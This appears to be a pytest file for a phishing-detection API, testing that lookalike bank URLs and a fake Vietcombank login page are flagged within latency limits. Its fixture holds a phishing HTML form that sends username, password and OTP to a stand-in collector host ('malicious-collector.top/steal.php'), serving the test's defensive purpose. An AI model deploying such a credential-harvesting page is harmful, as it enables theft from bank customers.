"""End-to-End Simulation Tests for Chrome Extension and Multimodal Lab API.

Simulates exact behavior of:
1. Chrome Extension Background Worker (origin-only requests to /v1/public/analyze)
2. Lab/Enterprise In-depth Multimodal Scanner (/v1/analyze with URL, DOM, Image, Infra Cache)
"""
import os
import time
from fastapi.testclient import TestClient
from api import main
from models.trained_pipeline import PIPELINE_MODEL_VERSION

TOKEN = "T" * 40

def test_chrome_extension_origin_scan_simulation(monkeypatch):
    """Simulate Chrome Extension tab load triggering /v1/public/analyze."""
    monkeypatch.setenv("PHISHVN_PUBLIC_API", "1")
    main._PUBLIC_RATE_EVENTS.clear()
    client = TestClient(main.app)

    # Warm up TestClient / pipeline on first request
    _ = client.post("/v1/public/analyze", json={"url": "https://example.com/"})

    # 1. Phishing origin simulation
    phish_origin = "https://techcombank-login-otp.com/"
    start = time.perf_counter()
    resp = client.post("/v1/public/analyze", json={"url": phish_origin})
    elapsed_ms = (time.perf_counter() - start) * 1000

    assert resp.status_code == 200
    data = resp.json()
    assert data["is_mock"] is False
    assert data["version"]["model"] == PIPELINE_MODEL_VERSION
    assert data["is_phishing"] is True
    assert data["confidence"] >= 0.5
    assert len(data["reasons"]) > 0
    assert elapsed_ms < 500  # Latency requirement

    # 2. Benign clean origin simulation
    benign_origin = "https://vietcombank.com.vn/"
    resp = client.post("/v1/public/analyze", json={"url": benign_origin})
    assert resp.status_code == 200
    data = resp.json()
    assert data["is_mock"] is False
    assert data["is_phishing"] is False


def test_multimodal_deep_scan_simulation(monkeypatch):
    """Simulate deep multimodal scanning with DOM, Viewport Image and Offline Infra Cache."""
    monkeypatch.delenv("PHISHVN_PUBLIC_API", raising=False)
    monkeypatch.setenv("PHISHVN_API_TOKEN", TOKEN)
    main._RATE_EVENTS.clear()
    client = TestClient(main.app)

    # Targeted phishing payload with fake DOM and base64 transparent PNG
    # 1x1 transparent png in base64:
    png_b64 = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII="
    sample_dom = """
    <html>
        <head><title>Dang nhap Vietcombank Digibank</title></head>
        <body>
            <form action="http://malicious-collector.top/steal.php" method="POST">
                <input type="text" name="username" placeholder="Ten dang nhap" />
                <input type="password" name="password" placeholder="Mat khau" />
                <input type="text" name="otp" placeholder="Ma OTP SMS" />
                <button type="submit">Xac nhan ngay truoc khi tai khoan bi khoa</button>
            </form>
        </body>
    </html>
    """

    payload = {
        "token": TOKEN,
        "url": "https://vietcombank-xacminh-dinhdanh.com/login",
        "dom": sample_dom,
        "viewport_image": {
            "mime": "image/png",
            "data_base64": png_b64,
            "width": 1280,
            "height": 800
        }
    }

    start = time.perf_counter()
    resp = client.post("/v1/analyze", json=payload)
    elapsed_ms = (time.perf_counter() - start) * 1000

    assert resp.status_code == 200
    data = resp.json()
    assert data["is_mock"] is False
    assert data["version"]["model"] == PIPELINE_MODEL_VERSION
    assert data["is_phishing"] is True
    assert data["confidence"] >= 0.70
    assert any("FORM" in r["code"] or "URL" in r["code"] or "BRAND" in r["code"] or "PHISH" in r["code"] for r in data["reasons"])
    assert elapsed_ms < 1000
